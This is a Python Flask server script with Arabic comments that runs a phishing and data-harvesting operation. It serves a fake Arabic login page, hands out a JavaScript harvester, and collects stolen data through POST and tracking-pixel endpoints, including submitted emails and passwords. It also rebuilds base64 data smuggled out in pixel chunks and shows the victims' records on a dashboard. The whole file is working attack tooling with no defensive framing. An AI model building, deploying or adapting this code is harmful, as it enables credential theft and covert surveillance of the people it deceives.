#!/usr/bin/env python3
"""collector.py — يستقبل البيانات من harvest.js ويعرضها"""
import base64, hashlib, html, json, os, time
from flask import Flask, Response, request

app    = Flask(__name__)
LOG    = os.environ.get('LOG', 'harvest.jsonl')
PUBLIC = os.environ.get('PUBLIC_URL', 'http://127.0.0.1:8000').rstrip('/')
HOST   = os.environ.get('HOST', '0.0.0.0')
PORT   = int(os.environ.get('PORT', '8000'))
HERE   = os.path.dirname(os.path.abspath(__file__))
_seen  = set()


def log(rec):
    if not isinstance(rec, dict):
        return
    try:
        blob = json.dumps(rec, sort_keys=True, ensure_ascii=False)
    except Exception:
        return
    h = hashlib.sha1((str(rec.get('sid')) + blob).encode()).hexdigest()
    if h in _seen:
        return
    _seen.add(h)
    rec['_ts'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
    rec['_ip'] = (request.headers.get('X-Forwarded-For') or request.remote_addr or '').split(',')[0].strip()
    rec['_ua'] = (request.headers.get('User-Agent') or '')[:300]
    with open(LOG, 'a', encoding='utf-8') as f:
        f.write(json.dumps(rec, ensure_ascii=False) + '\n')


@app.after_request
def cors(r):
    r.headers['Access-Control-Allow-Origin']      = request.headers.get('Origin', '*')
    r.headers['Access-Control-Allow-Credentials'] = 'true'
    r.headers['Access-Control-Allow-Headers']     = 'Content-Type'
    r.headers['Access-Control-Allow-Methods']     = 'GET, POST, OPTIONS'
    return r


@app.post('/h')
def h():
    raw = request.get_data(as_text=True) or '{}'
    try:
        rec = json.loads(raw)
    except Exception:
        rec = {'ev': 'raw', 'body': raw[:20000]}
    log(rec)
    return Response('ok', mimetype='text/plain')


@app.get('/px')
def px():
    log({'ev': 'px', 'sid': request.args.get('s', ''),
         'i': int(request.args.get('i', 0) or 0), 'd': request.args.get('d', '')})
    return Response(base64.b64decode('R0lGODlhAQABAAAAACw='), mimetype='image/gif')


@app.get('/p.js')
def pjs():
    js = open(os.path.join(HERE, 'harvest.js'), encoding='utf-8').read()
    js = js.replace('__ENDPOINT__', PUBLIC + '/h').replace('__PX__', PUBLIC + '/px')
    return Response(js, mimetype='application/javascript')


LURE = """<!doctype html><html lang="ar" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>تسجيل الدخول</title>
<style>
body{margin:0;font-family:system-ui,Segoe UI,Tahoma,sans-serif;background:#0f1115;color:#e8eaed;
display:flex;align-items:center;justify-content:center;height:100vh}
.c{background:#181b21;padding:34px 30px;border-radius:14px;width:330px;box-shadow:0 12px 40px #0008}
h2{margin:0 0 6px;font-size:20px}p.s{margin:0 0 22px;color:#8b93a1;font-size:13px}
label{font-size:12px;color:#8b93a1}input{width:100%;padding:11px 12px;margin:6px 0 14px;border-radius:8px;
border:1px solid #2b303a;background:#0f1115;color:#e8eaed;font-size:14px;box-sizing:border-box}
button{width:100%;padding:12px;border:0;border-radius:8px;background:#3b82f6;color:#fff;font-size:15px;cursor:pointer}
</style></head><body>
<div class="c"><h2>تسجيل الدخول</h2><p class="s">أدخل بياناتك للمتابعة</p>
<form method="post" action="/login-ok">
<label>البريد الإلكتروني</label><input type="email" name="email" autocomplete="username" required>
<label>كلمة المرور</label><input type="password" name="password" autocomplete="current-password" required>
<button type="submit">دخول</button></form></div>
<script src="/p.js"></script></body></html>"""


@app.get('/login')
def login():
    return Response(LURE, mimetype='text/html')


@app.post('/login-ok')
def login_ok():
    # نجمع بيانات النموذج كمان في سجل مستقل (احتياط لو الجافاسكربت انحجب)
    log({'ev': 'form-fallback', 'sid': 'server-side',
         'url': request.headers.get('Referer', ''),
         'form': {k: v for k, v in request.form.items()}})
    # نرجّع الضحية لصفحة يظن أنها "اللوحة" بعد الدخول
    return Response("""<!doctype html><meta charset="utf-8">
<title>تم الدخول</title>
<body style="font-family:system-ui;background:#0f1115;color:#e8eaed;display:flex;align-items:center;justify-content:center;height:100vh;margin:0">
<div style="text-align:center"><h2>تم تسجيل الدخول بنجاح</h2><p style="color:#8b93a1">جارٍ تحويلك...</p></div>
<script>setTimeout(function(){location.href='/login';},2500);</script>
</body>""", mimetype='text/html')


@app.get('/raw')
def raw():
    body = ''
    if os.path.exists(LOG):
        body = open(LOG, encoding='utf-8').read()
    return Response(body, mimetype='text/plain; charset=utf-8')


@app.get('/')
def dash():
    recs = []
    if os.path.exists(LOG):
        with open(LOG, encoding='utf-8') as f:
            for line in f:
                try:
                    recs.append(json.loads(line))
                except Exception:
                    pass

    chunks, plain = {}, []
    for r in recs:
        if r.get('ev') == 'px' and r.get('d'):
            chunks.setdefault(r.get('sid'), {})[int(r.get('i', 0))] = r['d']
        else:
            plain.append(r)
    for sid, ch in chunks.items():
        try:
            b = ''.join(ch[k] for k in sorted(ch)).replace('-', '+').replace('_', '/')
            b += '=' * (-len(b) % 4)
            plain.append({'ev': 'pixel-restored', 'sid': sid,
                          'body': json.loads(base64.b64decode(b).decode('utf-8', 'replace'))})
        except Exception:
            pass

    rows = []
    for r in plain[::-1][:400]:
        rows.append(
            '<tr><td>%s</td><td>%s</td><td><b>%s</b></td><td>%s</td><td>%s</td>'
            '<td><details><summary>json</summary><pre>%s</pre></details></td></tr>' % (
                html.escape(str(r.get('_ts', '?'))), html.escape(str(r.get('sid', ''))[:10]),
                html.escape(str(r.get('ev', ''))),
                html.escape(str(r.get('url') or r.get('path') or '')[:80]),
                html.escape(str(r.get('_ip', ''))),
                html.escape(json.dumps(r, ensure_ascii=False, indent=1))))

    return Response("""<!doctype html><meta charset="utf-8"><title>harvest</title>
<style>body{font:13px ui-monospace,Menlo,monospace;background:#0f1115;color:#d7dbe0;padding:18px}
table{border-collapse:collapse;width:100%%}td{border-bottom:1px solid #232a34;padding:6px;vertical-align:top}
pre{white-space:pre-wrap;max-height:340px;overflow:auto;background:#151a21;padding:8px;border-radius:6px}
b{color:#7dd3fc}summary{cursor:pointer;color:#8b93a1}</style>
<h3>%d سجل — <a href="/raw" style="color:#7dd3fc">raw</a></h3>
<table>%s</table>""" % (len(plain), ''.join(rows)), mimetype='text/html')


if __name__ == '__main__':
    print('dashboard : %s/' % PUBLIC)
    print('lure page : %s/login' % PUBLIC)
    app.run(host=HOST, port=PORT, threaded=True)